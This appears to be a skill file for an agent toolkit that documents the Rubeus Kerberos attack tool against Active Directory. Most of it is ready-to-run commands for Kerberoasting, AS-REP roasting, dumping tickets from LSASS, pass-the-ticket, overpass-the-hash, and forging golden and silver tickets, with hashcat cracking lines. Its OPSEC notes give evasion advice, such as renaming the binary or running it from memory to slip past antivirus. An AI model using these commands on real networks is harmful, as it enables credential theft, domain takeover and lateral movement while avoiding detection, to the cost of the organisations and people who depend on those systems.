---
name: "rubeus-kerberos"
description: "Kerberos attack toolkit — Kerberoast, AS-REP Roast, Pass-the-Ticket, Golden/Silver Ticket, and ticket manipulation."
tags: ["red-team", "active-directory", "kerberos", "credential-extraction", "lateral-movement"]
---
# rubeus-kerberos
Pure C# Kerberos interaction and abuse toolkit — Kerberoasting, AS-REP Roasting, Pass-the-Ticket, Overpass-the-Hash, Golden/Silver Tickets, ticket extraction, and renewal.

## When to use
- "Kerberoast" / "AS-REP roast" / "golden ticket" / "pass the ticket" / "steal tickets"
- Extracting Kerberos tickets for offline cracking
- Lateral movement using stolen/forged Kerberos tickets
- Forging Golden/Silver tickets after KRBTGT hash compromise
- Ticket harvesting from LSASS memory

## Prerequisites
- Binary: `D:\GoBag\09_SOFTWARE\Security_Tools\Rubeus\Rubeus.exe`
- Runs on domain-joined Windows machine
- Basic operations work as any domain user; ticket injection requires local admin
- KRBTGT hash required for Golden Ticket; service account hash for Silver Ticket
- ⚠️ MODERATE-HIGH detection — Kerberos TGS-REQ for many SPNs is flagged by AD monitoring

## Core commands

```powershell
# Set path
$rub = "D:\GoBag\09_SOFTWARE\Security_Tools\Rubeus\Rubeus.exe"

# --- KERBEROASTING ---

# Kerberoast all accounts with SPNs (request TGS tickets)
& $rub kerberoast /outfile:C:\temp\kerberoast_hashes.txt

# Kerberoast specific user
& $rub kerberoast /user:svcSQLServer /outfile:C:\temp\sql_hash.txt

# Kerberoast with alternate credentials
& $rub kerberoast /creduser:DOMAIN\user /credpassword:Password /outfile:C:\temp\hashes.txt

# Kerberoast — RC4 only (faster to crack than AES)
& $rub kerberoast /rc4opsec /outfile:C:\temp\hashes.txt

# Then crack with hashcat:
# hashcat -m 13100 C:\temp\kerberoast_hashes.txt rockyou.txt

# --- AS-REP ROASTING ---

# AS-REP roast all accounts with no preauth required
& $rub asreproast /outfile:C:\temp\asrep_hashes.txt

# AS-REP roast specific user
& $rub asreproast /user:testuser /format:hashcat /outfile:C:\temp\asrep.txt

# Crack: hashcat -m 18200 C:\temp\asrep_hashes.txt rockyou.txt

# --- TICKET HARVESTING ---

# List all tickets in current session
& $rub triage

# Dump all tickets (requires admin for other users)
& $rub dump

# Dump specific service tickets
& $rub dump /service:krbtgt

# Dump in kirbi format
& $rub dump /luid:0x12345 /nowrap

# --- PASS-THE-TICKET ---

# Import a .kirbi ticket into current session
& $rub ptt /ticket:C:\temp\ticket.kirbi

# Import base64-encoded ticket
& $rub ptt /ticket:BASE64_TICKET_HERE

# Verify ticket injection
& $rub triage

# Use klist to verify from cmd.exe
klist

# --- OVERPASS-THE-HASH (get TGT from NTLM hash) ---

# Request TGT using NTLM hash
& $rub asktgt /user:Administrator /rc4:NTLM_HASH_HERE /ptt

# Request TGT with AES256 key
& $rub asktgt /user:Administrator /aes256:AES_KEY_HERE /ptt

# Request TGT and save to file
& $rub asktgt /user:Administrator /rc4:NTLM_HASH /outfile:C:\temp\admin.kirbi

# --- GOLDEN TICKET ---
# Requires: KRBTGT NTLM hash, domain SID, domain name
& $rub golden /rc4:KRBTGT_NTLM_HASH /domain:corp.local /sid:S-1-5-21-XXXXX /user:Administrator /ptt

# Golden ticket with AES256 (stealthier — not detected by RC4 downgrade detection)
& $rub golden /aes256:KRBTGT_AES_KEY /domain:corp.local /sid:S-1-5-21-XXXXX /user:FakeUser /ptt

# --- SILVER TICKET ---
# Requires: service account NTLM hash, domain SID, service SPN
& $rub silver /rc4:SERVICE_NTLM_HASH /domain:corp.local /sid:S-1-5-21-XXXXX /user:Administrator /service:cifs /target:fileserver.corp.local /ptt

# --- TICKET RENEWAL ---
& $rub renew /ticket:C:\temp\ticket.kirbi /ptt

# --- MONITOR (watch for new tickets) ---
& $rub monitor /interval:5 /filteruser:Administrator
```

## GoBag offline path
`D:\GoBag\09_SOFTWARE\Security_Tools\Rubeus\`

## OPSEC notes
- Kerberoasting generates TGS-REQ for multiple SPNs in quick succession — detectable in DC logs
- Request only specific target SPNs rather than kerberoasting all
- RC4 ticket requests are flagged by AES-enforcement policies (downgrade detection)
- Golden tickets (forged TGTs) bypass normal authentication but not DC ticket validation after password change
- Silver tickets (forged service tickets) are harder to detect (no DC query needed)
- Monitor mode (`/monitor`) generates continuous LSASS reads — very noisy
- Rubeus.exe on disk is flagged by AV — rename or run from memory

## Keychain keys needed
- None

## Related skills
- bloodhound-ad
- mimikatz-dump
- impacket-suite
- hashcat-crack
- kerbrute-enum
